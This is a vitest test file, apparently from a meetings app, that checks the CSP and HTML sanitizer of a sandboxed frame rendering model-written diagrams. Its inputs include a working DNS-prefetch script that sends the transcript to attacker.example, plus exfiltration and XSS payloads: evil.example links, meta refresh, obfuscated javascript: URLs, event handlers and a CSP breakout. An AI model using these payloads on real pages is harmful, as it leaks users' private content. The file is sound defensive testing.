// The Meetings sketch frame's srcdoc contract.
//
// Every assertion here is a regression guard on a BLOCKING security finding:
// model-authored HTML rendered with `sandbox="allow-scripts"` and no CSP could
// exfiltrate meeting content, because a null origin blocks reading the parent
// page but places no restriction on outbound requests. The reported repro was an
// HTTPS image URL, so `img-src` granting no `https:` and `connect-src 'none'` are
// the two load-bearing directives — a test that merely asserts "a CSP exists"
// would pass on the vulnerable version and is deliberately not what this file
// does.
//
// A SECOND blocking finding followed: the CSP grants `script-src 'unsafe-inline'`
// and the frame re-parses the srcdoc string, so the model's own `<script>`
// executed — and live script can loop `document.createElement('link')` with
// `rel="dns-prefetch"` to stream the transcript out over DNS, which no CSP
// directive governs. The fix is at the root: the model's scripts are removed from
// the document. The "model scripts are inert" and "over-stripping" blocks below
// are that finding's guards, in both directions.
//
// HONEST NOTE ON WHAT THE NON-EXECUTION ASSERTIONS ACTUALLY PROVE. happy-dom
// (the test DOM) evaluates NO script at all — `disableJavaScriptEvaluation` is
// set in vite.config.ts, and even without it an appended inline `<script>` and an
// `<iframe srcdoc>` were both verified not to run under happy-dom 20. So there is
// no way here to observe a payload executing and then observe it stop; a test
// shaped as "assert window.__pwn is undefined" would pass identically on the
// VULNERABLE build and is worthless. These tests therefore assert
// STRUCTURALLY, on the serialized document that is handed to the frame: the
// model's `<script>` is not present in it, and neither is any other node that
// could host script or reach the network. That string IS the frame's whole input,
// so "absent from the string" is exactly "cannot run in the frame" — but it is a
// structural argument, not an observed one, and each assertion below was verified
// to FAIL when the strip is reverted to the old `recloneScripts(fragment, doc)`.

import { createHash } from 'node:crypto'
import { describe, it, expect } from 'vitest'

import { buildSketchSrcdoc, sketchBootstrapUrlFor, SKETCH_BOOTSTRAP_URL } from '../src/lib/sketchSrcdoc'
import { MERMAID_RUNTIME_PATH } from '../src/host/vendorPaths'
import { readSource } from './readSource'

const ORIGIN = 'http://localhost:5476'

/** The one copy of our bootstrap: the frame loads it by URL, the export inlines it. */
const BOOTSTRAP = readSource('sketch-bootstrap.js')

/** The document's whole `<body>`, which holds the model's markup and nothing of ours.
 *
 * Every "did the model's X survive?" assertion runs against THIS, not the whole
 * srcdoc: the head carries our own two `<script src>`, so a naive
 * `not.toContain('<script')` on the full document could never pass. */
function modelBody(html: string): string {
  const out = buildSketchSrcdoc(html, ORIGIN)
  const bodyAt = out.indexOf('<body>')
  expect(bodyAt, 'no <body> in the built srcdoc').toBeGreaterThanOrEqual(0)
  return out.slice(bodyAt + '<body>'.length, out.lastIndexOf('</body>'))
}

/** Run our bootstrap against *doc*, with *mermaid* as the frame's `window.mermaid`. */
function runBootstrap(doc: Document, mermaid?: unknown): void {
  new Function('window', 'document', BOOTSTRAP)({ mermaid }, doc)
  // It waits for this event in a document that is still loading, as the frame's is.
  if (doc.readyState === 'loading') doc.dispatchEvent(new Event('DOMContentLoaded'))
}

/** The CSP `content="…"` value, read back out of the built document. */
function cspOf(out: string): string {
  const m = out.match(/http-equiv="Content-Security-Policy" content="([^"]*)"/)
  expect(m, 'no CSP meta found in the built srcdoc').toBeTruthy()
  return m![1]
}

/** One directive's value (everything after its name, before the `;`). */
function directive(out: string, name: string): string {
  const found = cspOf(out)
    .split(';')
    .map(d => d.trim())
    .find(d => d === name || d.startsWith(name + ' '))
  expect(found, `directive ${name} missing from policy: ${cspOf(out)}`).toBeTruthy()
  return found!.slice(name.length).trim()
}

describe('buildSketchSrcdoc — egress is impossible', () => {
  it("sets connect-src 'none' so fetch/XHR/WebSocket/sendBeacon cannot leave the frame", () => {
    // The direct exfil primitive: fetch('https://evil/?d='+document.body.innerText).
    expect(directive(buildSketchSrcdoc('<p>x</p>', ORIGIN), 'connect-src')).toBe("'none'")
  })

  it('grants img-src no https: and no origin — only inline data:', () => {
    // The EXACT reported repro: new Image().src = 'https://evil/?d='+secret.
    // `img-src` also governs CSS `background: url(…)`, so this closes that too.
    const value = directive(buildSketchSrcdoc('<p>x</p>', ORIGIN), 'img-src')
    expect(value).toBe('data:')
    expect(value).not.toContain('https:')
    expect(value).not.toContain('http')
    expect(value).not.toContain('*')
  })

  it('never allows https: or a wildcard anywhere in the policy', () => {
    // A single stray `https:` or `*` in ANY fetch directive reopens the finding —
    // script-src, style-src and font-src are egress channels just like img-src.
    const csp = cspOf(buildSketchSrcdoc('<p>x</p>', 'https://dash.example'))
    // The only permitted https token is the pinned same-origin Mermaid FILE. (Our
    // bootstrap's URL is the bundle's own, a file: URL in this suite.)
    const tokens = csp.replace(/https:\/\/dash\.example\/vendor\/mermaid\.min\.js/g, '')
    expect(tokens).not.toContain('https:')
    expect(tokens).not.toContain('*')
  })

  it("starts from default-src 'none' so unnamed fetch types (incl. frames) are denied", () => {
    const out = buildSketchSrcdoc('<p>x</p>', ORIGIN)
    expect(directive(out, 'default-src')).toBe("'none'")
    // frame-src is deliberately absent: an <iframe src="https://evil/?d=…"> is
    // just as good an exfil channel, and default-src 'none' already denies it.
    expect(cspOf(out)).not.toContain('frame-src')
  })

  it("pins form-action and base-uri to 'none'", () => {
    const out = buildSketchSrcdoc('<p>x</p>', ORIGIN)
    // form-action does NOT fall back to default-src: without it an auto-submitting
    // <form action="https://evil"> exfils by navigation.
    expect(directive(out, 'form-action')).toBe("'none'")
    // A <base href> would re-point every relative URL — including the Mermaid
    // script path — at an attacker origin.
    expect(directive(out, 'base-uri')).toBe("'none'")
  })

  it('grants no dynamic-exec primitive (no unsafe-eval)', () => {
    // The vendored mermaid bundle needs none, so the frame gets none.
    expect(cspOf(buildSketchSrcdoc('<p>x</p>', ORIGIN))).not.toContain("'unsafe-eval'")
  })
})

describe('buildSketchSrcdoc — injection order', () => {
  it('emits the CSP meta before any model-authored byte', () => {
    // A <meta> CSP only binds from where it is parsed. Anything allowed to parse
    // ahead of it — an <img>, a <script>, an auto-submitting <form> — fires under
    // NO policy, which is the whole reason order is load-bearing here.
    const out = buildSketchSrcdoc('<img src="https://evil.example/x" id="pwn">', ORIGIN)
    const cspAt = out.indexOf('Content-Security-Policy')
    const modelAt = out.indexOf('id="pwn"')
    expect(cspAt).toBeGreaterThanOrEqual(0)
    expect(modelAt).toBeGreaterThan(cspAt)
  })

  it('emits the CSP meta before the Mermaid script and our own bootstrap', () => {
    const out = buildSketchSrcdoc('<p>x</p>', ORIGIN)
    const cspAt = out.indexOf('Content-Security-Policy')
    expect(out.indexOf(MERMAID_RUNTIME_PATH)).toBeGreaterThan(cspAt)
    // Mermaid first: the bootstrap reads `window.mermaid` as it runs.
    expect(out.indexOf('<script src=')).toBeGreaterThan(cspAt)
    expect(out.indexOf(`<script src="${SKETCH_BOOTSTRAP_URL}"`))
      .toBeGreaterThan(out.indexOf(`<script src="${ORIGIN}${MERMAID_RUNTIME_PATH}"`))
  })

  it('makes the CSP meta the first element in <head>', () => {
    const out = buildSketchSrcdoc('<p>x</p>', ORIGIN)
    expect(out).toContain('<head><meta http-equiv="Content-Security-Policy"')
  })
})

describe('buildSketchSrcdoc — Mermaid is same-origin and offline', () => {
  it('loads Mermaid from the vendored same-origin path, not a CDN', () => {
    const out = buildSketchSrcdoc('<p>x</p>', ORIGIN)
    expect(out).toContain(`<script src="${ORIGIN}${MERMAID_RUNTIME_PATH}"`)
    expect(out).not.toContain('cdn.jsdelivr.net')
    expect(out).not.toContain('unpkg.com')
    expect(out).not.toContain('cdnjs.cloudflare.com')
  })

  it('loads Mermaid via CORS so the null-origin frame passes Chrome PNA', () => {
    // This srcdoc is a null-origin sandboxed iframe (NON-secure context) and on
    // the default deployment the runtime src is a loopback address — the same
    // Private Network Access mechanism that blocked the widget Tailwind
    // runtime (issue #6181). crossorigin="anonymous" routes the load through
    // CORS so the gateway's /vendor Access-Control-Allow-Origin approval can
    // apply; without it the Mermaid load hard-fails on stock deployments.
    const out = buildSketchSrcdoc('<p>x</p>', ORIGIN)
    expect(out).toContain(
      `<script src="${ORIGIN}${MERMAID_RUNTIME_PATH}" crossorigin="anonymous"></script>`,
    )
  })

  it('loads our bootstrap from its own file, via CORS as well', () => {
    // An app's ui/ files answer `Origin: null` with an approval of their own.
    expect(buildSketchSrcdoc('<p>x</p>', ORIGIN)).toContain(
      `<script src="${SKETCH_BOOTSTRAP_URL}" crossorigin="anonymous"></script>`,
    )
    expect(SKETCH_BOOTSTRAP_URL.endsWith('/sketch-bootstrap.js')).toBe(true)
  })

  it('pins script-src to exactly those two files, not to the bare origin', () => {
    // Same least-privilege shape as widgetSrcdoc pinning Tailwind: a script URL
    // is itself an egress channel, so the whole origin must not be allowed.
    const value = directive(buildSketchSrcdoc('<p>x</p>', ORIGIN), 'script-src')
    expect(value.split(' ')).toEqual([`${ORIGIN}${MERMAID_RUNTIME_PATH}`, SKETCH_BOOTSTRAP_URL])
  })

  it('finds the bootstrap beside the bundle, under any base path or relay prefix', () => {
    const at = 'apps/meetings/ui'
    for (const prefix of ['http://h:6776', 'https://h/proxy/kc', 'https://h/instance-pane/c4p']) {
      expect(sketchBootstrapUrlFor(`${prefix}/${at}/dist/index.mjs?v=1`)).toBe(
        `${prefix}/${at}/sketch-bootstrap.js`,
      )
    }
  })

  it('still names Mermaid by path alone when there is no browser origin to pin', () => {
    // A path-only script source matches nothing, so an empty origin denies the
    // script rather than widening the policy.
    const value = directive(buildSketchSrcdoc('<p>x</p>', ''), 'script-src')
    expect(value.split(' ')).toEqual([MERMAID_RUNTIME_PATH, SKETCH_BOOTSTRAP_URL])
  })
})

describe('sketch-bootstrap.js', () => {
  const page = (body: string) => new DOMParser().parseFromString(`<body>${body}</body>`, 'text/html')

  it('draws the diagram blocks with our settings and nothing else', () => {
    // suppressErrorRendering: a real regression (see MarkdownRenderer.mermaid.test.tsx).
    // Without it a parse error leaks an orphaned temp <div id="dmermaid-*"> that
    // render() only cleans up on success. startOnLoad off and an explicit run, so our
    // initialize() config is guaranteed to be the one in effect. suppressErrors: one
    // bad diagram does not abort the rest.
    const calls: unknown[] = []
    const mermaid = {
      initialize: (config: unknown) => calls.push(config),
      run: (options: unknown) => calls.push(options),
    }
    runBootstrap(page('<div class="mermaid">graph LR;A---B</div>'), mermaid)
    expect(calls).toEqual([
      {
        startOnLoad: false,
        securityLevel: 'strict',
        suppressErrorRendering: true,
        fontFamily: 'inherit',
        theme: 'default',
      },
      { querySelector: '.mermaid', suppressErrors: true },
    ])
  })

  it('promotes a fenced ```mermaid code block into a div.mermaid', () => {
    // A fenced block reaches us as <pre><code class="language-mermaid">, which
    // mermaid's '.mermaid' selector would never see.
    const doc = page('<pre><code class="language-mermaid">graph TD;A---B</code></pre>')
    runBootstrap(doc, { initialize: () => {}, run: () => {} })
    expect(doc.querySelector('pre')).toBeNull()
    expect(doc.querySelector('div.mermaid')!.textContent).toBe('graph TD;A---B')
  })

  it("leaves the diagram's source on screen when Mermaid did not load", () => {
    const source =
      '<div class="mermaid">graph LR;A---B</div>' +
      '<pre><code class="language-mermaid">graph TD;C---D</code></pre>'
    const doc = page(source)
    runBootstrap(doc, undefined)
    expect(doc.body.innerHTML).toBe(source)
  })

  it("leaves the diagram's source on screen when Mermaid throws", () => {
    const doc = page('<div class="mermaid">graph LR;A---B</div>')
    const broken = () => {
      throw new Error('broken runtime')
    }
    expect(() => runBootstrap(doc, { initialize: broken, run: broken })).not.toThrow()
    expect(doc.body.textContent).toBe('graph LR;A---B')
  })

  it('has its source in the frame before any script runs, and nothing hides it', () => {
    // When the file itself does not load, this markup is what the reader sees.
    const out = buildSketchSrcdoc('<div class="mermaid">graph LR;A---B</div>', ORIGIN)
    expect(out).toContain('<div class="mermaid">graph LR;A---B</div>')
    expect(out).not.toMatch(/display:\s*none|visibility:\s*hidden|opacity:\s*0/)
  })
})

describe('buildSketchSrcdoc — the frame still works for the agent normally', () => {
  it('keeps plain HTML/CSS tables working (the other documented output)', () => {
    const out = buildSketchSrcdoc(
      '<table><tr><th>Option</th></tr><tr><td style="color:red">A</td></tr></table>',
      ORIGIN,
    )
    expect(out).toContain('<table>')
    expect(out).toContain('<th>Option</th>')
    expect(out).toContain('style="color:red"')
    // Inline style attributes and Mermaid's injected <style> need this.
    expect(directive(out, 'style-src')).toBe("'unsafe-inline'")
  })

  it('produces a standards-mode document', () => {
    expect(buildSketchSrcdoc('<p>x</p>', ORIGIN).startsWith('<!DOCTYPE html>')).toBe(true)
  })

  it('handles empty output without throwing', () => {
    expect(() => buildSketchSrcdoc('', ORIGIN)).not.toThrow()
  })
})

describe('buildSketchSrcdoc — the model cannot run script in this frame', () => {
  // ROOT CAUSE of the DNS-exfiltration finding. The frame re-parses the srcdoc
  // string, so a `<script>` surviving into it is parser-inserted there and RUNS —
  // and `script-src 'unsafe-inline'` permits it. Live script reads
  // `document.body.innerText` (the transcript) and appends one
  // `<link rel="dns-prefetch">` per 63-char label in a loop; nothing rate-limits
  // that and no CSP directive governs DNS. Removing the script is what closes it;
  // a `<link>`-only strip is defeated by `document.createElement('link')`.

  it("drops the model's inline <script> entirely, payload and all", () => {
    // The payload is the actual attack from the finding, so the assertions below
    // are about THIS shape, not a toy.
    const attack =
      '<p>Roadmap</p><script>' +
      'var d = document.body.innerText;' +
      'for (var i = 0; i < d.length; i += 60) {' +
      '  var l = document.createElement("link"); l.rel = "dns-prefetch";' +
      '  l.href = "https://" + encodeURIComponent(d.substr(i, 60)) + ".attacker.example";' +
      '  document.head.appendChild(l);' +
      '}</script>'
    const body = modelBody(attack)
    // No script element in the model's region of the document...
    expect(body).not.toContain('<script')
    // ...and none of the payload text either, so there is nothing for the frame to
    // re-parse: no `document` reference, no link append, no attacker host.
    expect(body).not.toContain('document.body.innerText')
    expect(body).not.toContain('createElement')
    expect(body).not.toContain('dns-prefetch')
    expect(body).not.toContain('attacker.example')
    // The surrounding prose still renders — this is a strip, not a bail-out.
    expect(body).toContain('<p>Roadmap</p>')
  })

  it('drops a <script> nested deep inside the model markup', () => {
    // A top-level-only strip would miss this. `querySelectorAll` is used precisely
    // so depth is irrelevant.
    const body = modelBody(
      '<div><section><p>keep</p><script>window.__deep = 1</script></section></div>',
    )
    expect(body).not.toContain('<script')
    expect(body).not.toContain('window.__deep')
    expect(body).toContain('<p>keep</p>')
  })

  it('drops an SVG <script>, which a namespace-blind reader would miss', () => {
    // SVG has its own script element. It shares the local name, so the same
    // selector catches it — this pins that, since an SVG-namespaced node is the
    // classic way a sanitizer gets bypassed.
    const body = modelBody(
      '<svg><circle r="1"></circle><script>window.__svg = 1</script></svg>',
    )
    expect(body).not.toContain('<script')
    expect(body).not.toContain('window.__svg')
    // Non-script SVG survives, so a diagram drawn as raw SVG still renders.
    expect(body).toContain('<circle r="1">')
  })

  it('drops a <script> hidden inside a <template>', () => {
    // `template.content` is a separate inert fragment that `querySelectorAll` on
    // the host does NOT descend into, so an element/attribute walk alone would
    // sail straight past this and the script would run the moment anything cloned
    // it. The whole `<template>` is therefore removed.
    const body = modelBody('<template><script>window.__tpl = 1</script></template><p>after</p>')
    expect(body).not.toContain('<template')
    expect(body).not.toContain('window.__tpl')
    expect(body).toContain('<p>after</p>')
  })

  it('drops a <script> hidden inside a <noscript>', () => {
    // With scripting enabled a real browser parses noscript children as TEXT, so
    // this is inert there — but happy-dom exposes the inner <script> as an
    // element. Depending on a per-engine parsing difference for a security
    // property is the reasoning that produced this finding, so both engines are
    // made to agree.
    const body = modelBody('<noscript><script>window.__ns = 1</script></noscript><p>after</p>')
    expect(body).not.toContain('<script')
    expect(body).not.toContain('window.__ns')
    expect(body).toContain('<p>after</p>')
  })

  it('strips on* event-handler attributes — script by another name', () => {
    // These would survive a <script>-only strip and are just as good a foothold:
    // an `onerror` on a broken <img> fires with no user interaction at all.
    const body = modelBody(
      '<p onclick="steal()" ONLOAD="steal2()">hi</p>' +
      '<img src="data:," onerror="steal3()">' +
      '<body onpageshow="steal4()"><svg onload="steal5()"></svg>',
    )
    expect(body).not.toContain('onclick')
    // Matching is case-insensitive: the attribute name is lowercased before the
    // `on` prefix test, so ONLOAD/onLoad cannot slip through.
    expect(body.toLowerCase()).not.toContain('onload')
    expect(body).not.toContain('onerror')
    expect(body).not.toContain('onpageshow')
    expect(body).not.toContain('steal')
    // The elements themselves survive; only the handlers are removed.
    expect(body).toContain('<p>hi</p>')
  })

  it('strips a javascript: URL, including the whitespace/case-obfuscated forms', () => {
    // No CSP fetch directive covers `javascript:` — it is a navigation, not a
    // fetch — so the scheme has to be refused here. The HTML URL parser ignores
    // leading whitespace and embedded control characters, so a raw
    // `startsWith('javascript:')` misses both forms below.
    const body = modelBody(
      '<a href="  JAVASCRIPT:alert(1)" id="a1">x</a>' +
      '<a href="ja&#9;vascript:alert(2)" id="a2">y</a>' +
      '<svg><use xlink:href="javascript:alert(3)"></use></svg>',
    )
    expect(body.toLowerCase()).not.toContain('javascript:')
    expect(body).not.toContain('alert(')
    // The anchors stay in the document — the link is just defanged.
    expect(body).toContain('id="a1"')
    expect(body).toContain('id="a2"')
  })

  it('refuses a data: URL that is not an image, and keeps the one that is', () => {
    // `data:text/html,<script>…` is script execution by navigation; `data:image/*`
    // is the single form the CSP's `img-src data:` deliberately permits.
    const body = modelBody(
      '<img src="data:image/png;base64,iVBORw0KGgo=" id="ok">' +
      '<iframe src="data:text/html,%3Cscript%3E" id="bad"></iframe>' +
      '<a href="data:text/html,x" id="badlink">y</a>',
    )
    expect(body).toContain('src="data:image/png;base64,iVBORw0KGgo="')
    expect(body).not.toContain('data:text/html')
  })

  it('drops an SVG <animate>/<set> that would write a URL attribute back', () => {
    // An animation targeting `href` re-adds the URL AFTER the scrub has run, so the
    // attribute pass has to take the animation's target away.
    const body = modelBody(
      '<svg><a><animate attributeName="href" values="javascript:alert(1)"></animate>' +
      '<set attributeName="xlink:href" to="javascript:alert(2)"></set></a></svg>',
    )
    expect(body).not.toContain('attributeName')
    expect(body).not.toContain('attributename')
  })

  it('drops every other script-hosting or navigating element the DOM exposes', () => {
    // Enumerated because each one is a distinct way back to the same channel:
    //   iframe srcdoc — a whole nested document, where this scrub has not run
    //   object/embed  — plugin + scripted-document hosts that also fetch
    //   meta refresh  — exfiltration by navigation; form-action does not cover it
    //   base          — repoints every relative URL, including our Mermaid path
    const body = modelBody(
      '<iframe srcdoc="&lt;script&gt;parent.x()&lt;/script&gt;"></iframe>' +
      '<object data="https://evil.example/x"></object>' +
      '<embed src="https://evil.example/y">' +
      '<meta http-equiv="refresh" content="0;url=https://evil.example/?d=leak">' +
      '<base href="https://evil.example/">' +
      '<p>survivor</p>',
    )
    expect(body).not.toContain('<iframe')
    expect(body).not.toContain('<object')
    expect(body).not.toContain('<embed')
    expect(body).not.toContain('<meta')
    expect(body).not.toContain('<base')
    expect(body).not.toContain('evil.example')
    expect(body).toContain('<p>survivor</p>')
  })

  it('drops EVERY <link>, not just the speculative rels', () => {
    // The declarative half of the reported channel, plus the decision to remove the
    // element rather than allowlist `rel` tokens: no rel has a legitimate use in
    // this frame (a remote stylesheet cannot load under `style-src 'unsafe-inline'`
    // with no origin, and an icon is meaningless in the panel), and a token list
    // would have to be maintained forever against a spec that keeps adding
    // speculative rels — the exact failure mode this finding came from.
    const body = modelBody(
      '<link rel="dns-prefetch" href="https://evil.example">' +
      '<link rel="preconnect" href="https://evil2.example">' +
      '<link rel="prefetch" href="https://evil3.example">' +
      '<link rel="stylesheet" href="https://evil4.example/x.css">' +
      '<link rel="icon" href="https://evil5.example/f.ico">' +
      '<p>survivor</p>',
    )
    expect(body).not.toContain('<link')
    expect(body).not.toContain('dns-prefetch')
    expect(body).not.toContain('evil')
    expect(body).toContain('<p>survivor</p>')
  })

  it('matches rel case-insensitively and token-wise, so rel="x preconnect" goes too', () => {
    // The bypass a `rel === 'dns-prefetch'` equality check would allow. Element-
    // level removal makes both shapes moot, which is the point of the decision —
    // this asserts the outcome, so it holds whichever way the matcher is written.
    const body = modelBody(
      '<link rel="x PreConnect" href="https://evil.example">' +
      '<link rel="stylesheet DNS-PREFETCH" href="https://evil2.example">' +
      '<p>survivor</p>',
    )
    expect(body).not.toContain('<link')
    expect(body.toLowerCase()).not.toContain('preconnect')
    expect(body.toLowerCase()).not.toContain('dns-prefetch')
    expect(body).toContain('<p>survivor</p>')
  })

  it('leaves exactly one script in the whole document — ours', () => {
    // The positive form of the invariant: whatever the model sends, the frame's
    // only executable code is the Mermaid bootstrap we author from a fixed literal
    // (plus the vendored runtime's <script src>, asserted separately above).
    // Mixed case on purpose. HTML tag names are case-INSENSITIVE, so `<SCRIPT>` is a
    // script tag; the scrubber handles this correctly because it removes nodes via
    // `querySelectorAll('script')` rather than by matching source text. The assertion
    // below is what had the gap: `/<script>/g` is case-SENSITIVE, so an upper-case
    // survivor would not have been counted and this test would have passed while
    // reporting a number that was not the real one. (CodeQL `js/bad-tag-filter`
    // flagged the regex; the production path was already sound.)
    const out = buildSketchSrcdoc(
      '<script>a()</script><div class="mermaid">graph LR;A---B</div><SCRIPT>b()</SCRIPT>',
      ORIGIN,
    )
    // `<script` (any case, no `>`) also counts an attribute-bearing `<script src=…>`,
    // which both of ours are — the point is the TOTAL, not just the bare-tag form, or
    // a model script with an attribute would slip past the count.
    const scripts = out.match(/<script[\s>]/gi) || []
    expect(scripts.length).toBe(2) // the vendored runtime + our bootstrap, both by src
    expect(out).not.toContain('a()')
    expect(out).not.toContain('b()')
  })
})

describe('buildSketchSrcdoc — a link cannot navigate the frame off-origin', () => {
  // A NAVIGATION is not a sub-resource fetch, so no CSP directive constrains where
  // it goes: `form-action` covers form submission only, `default-src` does not
  // apply, and `navigate-to` never shipped. The frame cannot move the dashboard
  // (no `allow-top-navigation`) but it CAN navigate itself, and the request carries
  // whatever the model put in the path. So a remote `href` is a live exfiltration
  // channel needing only a click — the same hole this file already closes for
  // `<meta http-equiv="refresh">`, reached through an ordinary link.

  it('strips a remote href carrying meeting content', () => {
    const body = modelBody(
      '<a href="https://attacker.example/?d=Q3-revenue-was-4.2M">Architecture</a>',
    )
    expect(body).not.toContain('attacker.example')
    expect(body).not.toContain('href="https')
    // The label survives — the scrub removes the channel, not the diagram.
    expect(body).toContain('Architecture')
  })

  it.each([
    ['protocol-relative', '//attacker.example/x'],
    ['http', 'http://attacker.example/x'],
    ['scheme-relative path', '/absolute/path'],
    ['relative path', 'some/other/page'],
    ['whitespace-obfuscated', ' https://attacker.example/x'],
  ])('strips a %s href', (_label, value) => {
    const body = modelBody(`<a href="${value}">t</a>`)
    expect(body).not.toContain('attacker.example')
    expect(body).not.toContain(`href="${value}"`)
  })

  it('strips a remote xlink:href on an SVG anchor', () => {
    const body = modelBody(
      '<svg><a xlink:href="https://attacker.example/?d=secret"><text>n</text></a></svg>',
    )
    expect(body).not.toContain('attacker.example')
  })

  it('KEEPS a fragment href, which is what Mermaid emits', () => {
    // Mermaid links diagram nodes with `href="#id"` and reaches <defs> by
    // `xlink:href="#gradient"`. A bare `#fragment` cannot resolve anywhere but
    // this document, so it is kept — stripping it would blank real diagrams.
    const body = modelBody('<a href="#node-3">n</a><svg><use xlink:href="#sym"/></svg>')
    expect(body).toContain('href="#node-3"')
    expect(body).toContain('#sym')
  })
})

describe('buildSketchSrcdoc — the scrub does not over-strip (false-negative guards)', () => {
  // The other half of the trade. Dropping model scripts is only affordable because
  // Mermaid is driven by OUR bootstrap from declarative markup and tables are pure
  // HTML/CSS — the two outputs meetings-sketch-artist.json actually asks for. If a
  // future tightening breaks either, these fail before a user sees a blank panel.

  it('a div.mermaid diagram survives the scrub intact', () => {
    // ON THE ARROW: `---` (a link) instead of the idiomatic `-->`. happy-dom
    // DUPLICATES a text run containing `-->`, treating it as a stray comment close
    // (`A-->B` round-trips as `AA--&gt;B`). It is not our code path — a bare
    // markup-parsing assignment reproduces it identically — and Chromium was
    // verified to round-trip the arrow correctly. Asserting happy-dom's buggy
    // output would bake the bug into the suite.
    const body = modelBody(
      '<h2>Ingest path</h2><div class="mermaid">graph LR;A---B;B---C</div>',
    )
    expect(body).toContain('<div class="mermaid">graph LR;A---B;B---C</div>')
    expect(body).toContain('<h2>Ingest path</h2>')
    // And the renderer that picks it up is still in the document.
    const out = buildSketchSrcdoc('<div class="mermaid">graph LR;A---B</div>', ORIGIN)
    expect(out).toContain(`<script src="${SKETCH_BOOTSTRAP_URL}"`)
  })

  it('a fenced ```mermaid block survives, so promote() can still normalize it', () => {
    // It arrives as <pre><code class="language-mermaid">. Losing the wrapper (or
    // the class) would leave the bootstrap nothing to promote.
    const body = modelBody(
      '<pre><code class="language-mermaid">sequenceDiagram;A->>B: hi</code></pre>',
    )
    expect(body).toContain('class="language-mermaid"')
    expect(body).toContain('sequenceDiagram')
  })

  it('an HTML/CSS table survives with its inline styling', () => {
    // The agent's other documented output. Inline `style=` is how it is expected to
    // format, so an over-eager attribute pass would flatten every comparison table
    // in the product.
    const body = modelBody(
      '<table style="border-collapse:collapse">' +
      '<tr><th style="text-align:left">Option</th><th>Cost</th></tr>' +
      '<tr><td style="color:#b00">Rewrite</td><td>High</td></tr></table>',
    )
    expect(body).toContain('style="border-collapse:collapse"')
    expect(body).toContain('<th style="text-align:left">Option</th>')
    expect(body).toContain('style="color:#b00"')
    expect(body).toContain('<td>High</td>')
  })

  it('keeps a fragment link, its text, and a data: image', () => {
    // This assertion previously required `href="https://example.com/doc"` to
    // SURVIVE, on the reasoning that only executable schemes are refused and a
    // remote fetch is already refused by `default-src 'none'`. That reasoning
    // holds for a sub-resource and NOT for a navigation, which no CSP directive
    // constrains — so the assertion was encoding the exfiltration channel it was
    // meant to bound. A remote href is now stripped (see the navigation suite
    // above); the link TEXT still survives, which is what keeps the frame useful.
    const body = modelBody(
      '<a href="#section-2">jump</a>' +
      '<a href="https://example.com/doc">ref</a>' +
      '<img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=" alt="legend">',
    )
    expect(body).toContain('href="#section-2"')
    expect(body).not.toContain('href="https://example.com/doc"')
    expect(body).toContain('ref')
    expect(body).toContain('data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=')
    expect(body).toContain('alt="legend"')
  })

  it('keeps ordinary structural markup and a class/id/aria attribute', () => {
    // A blunt "strip all attributes" fix would pass every security assertion above
    // and destroy the frame. This is the guard against that.
    const body = modelBody(
      '<section id="arch" class="grid" aria-label="Architecture" data-step="1">' +
      '<ul><li><strong>API</strong> gateway</li></ul></section>',
    )
    expect(body).toContain('id="arch"')
    expect(body).toContain('class="grid"')
    expect(body).toContain('aria-label="Architecture"')
    expect(body).toContain('data-step="1"')
    expect(body).toContain('<strong>API</strong>')
  })
})

describe('buildSketchSrcdoc — model HTML never enters a template literal', () => {
  it('adopts model markup as DOM nodes, so a quote cannot break out of the CSP attribute', () => {
    // The concrete danger of string-concatenating untrusted HTML into a document
    // template: a payload crafted to close the content="…" attribute could
    // neuter or rewrite the policy. Adopting via createContextualFragment and
    // serializing makes that structurally impossible — the payload is escaped
    // text/attribute content by the time it is serialized.
    const out = buildSketchSrcdoc(
      '<p title=\'"><meta http-equiv="Content-Security-Policy" content="default-src *">\'>x</p>',
      ORIGIN,
    )
    // Exactly ONE policy in the document, and it is still ours.
    expect(out.match(/http-equiv="Content-Security-Policy"/g)!.length).toBe(1)
    expect(directive(out, 'default-src')).toBe("'none'")
    expect(cspOf(out)).not.toContain('*')
  })

  it('escapes a raw </head> attempt instead of restructuring the document', () => {
    const out = buildSketchSrcdoc('<p>a &lt;/head&gt; b</p>', ORIGIN)
    expect(out.match(/<head>/g)!.length).toBe(1)
  })
})

describe('buildSketchSrcdoc — only our own scripts may run', () => {
  // The scrub is a denylist; this is the allowlist behind it. `script-src`
  // grants no 'unsafe-inline', so markup the scrub misses (an inline <script>,
  // an on*= handler, a javascript: URL) is refused by the browser. The exported
  // file inlines our two scripts, and each must hash to a source in its policy or
  // our own Mermaid would be refused too. Hashes are recomputed with node:crypto
  // over the text the frame will parse, independently of the code under test.
  const sha = (js: string) => `'sha256-${createHash('sha256').update(js, 'utf8').digest('base64')}'`
  // CRLF, a </script> and non-ASCII (é, an astral emoji): the parser rewrites the
  // first two and the hash is over UTF-8 bytes, so each could break the pin.
  const runtime = 'window.mermaid = {run(){}, initialize(){}};\r\nvar s = "</script> é 😀";'
  const scriptsOf = (doc: string) =>
    Array.from(new DOMParser().parseFromString(doc, 'text/html').querySelectorAll('script'))

  it('gives the live frame no inline script and no inline or hash source', () => {
    // The page that holds the frame can stop admitting inline script, and a srcdoc
    // document runs under that policy too.
    const doc = buildSketchSrcdoc('<p>x</p>', ORIGIN)
    expect(scriptsOf(doc)).toHaveLength(2)
    for (const script of scriptsOf(doc)) {
      expect(script.hasAttribute('src')).toBe(true)
      expect(script.textContent).toBe('')
    }
    expect(directive(doc, 'script-src')).not.toContain("'")
  })

  it('pins both inlined scripts of the exported file by hash', () => {
    const doc = buildSketchSrcdoc('<p>x</p>', '', { runtime, bootstrap: BOOTSTRAP })
    const scripts = scriptsOf(doc)
    expect(directive(doc, 'script-src').split(' ')).toEqual(scripts.map(s => sha(s.textContent ?? '')))
    expect(scripts).toHaveLength(2)
    expect(scripts[1].textContent).toBe(BOOTSTRAP)
  })

  it('drops integrity, so a hash source cannot admit a model script URL', () => {
    // Defense in depth for a scrub miss: a hash in script-src also admits an
    // external script whose integrity names it, and its request leaves first.
    const body = buildSketchSrcdoc('<p integrity="sha256-x">a</p><svg><a integrity="sha256-y"></a></svg>', ORIGIN)
    expect(body).not.toContain('integrity=')
  })
})

describe('buildSketchSrcdoc with an inlined runtime — the exported file', () => {
  it('keeps the frame policy first in <head> and names no script origin', () => {
    const out = buildSketchSrcdoc('<p>x</p>', '', { runtime: 'window.mermaid = {}', bootstrap: BOOTSTRAP })
    expect(directive(out, 'script-src')).toMatch(/^'sha256-[A-Za-z0-9+/]{43}=' 'sha256-[A-Za-z0-9+/]{43}='$/)
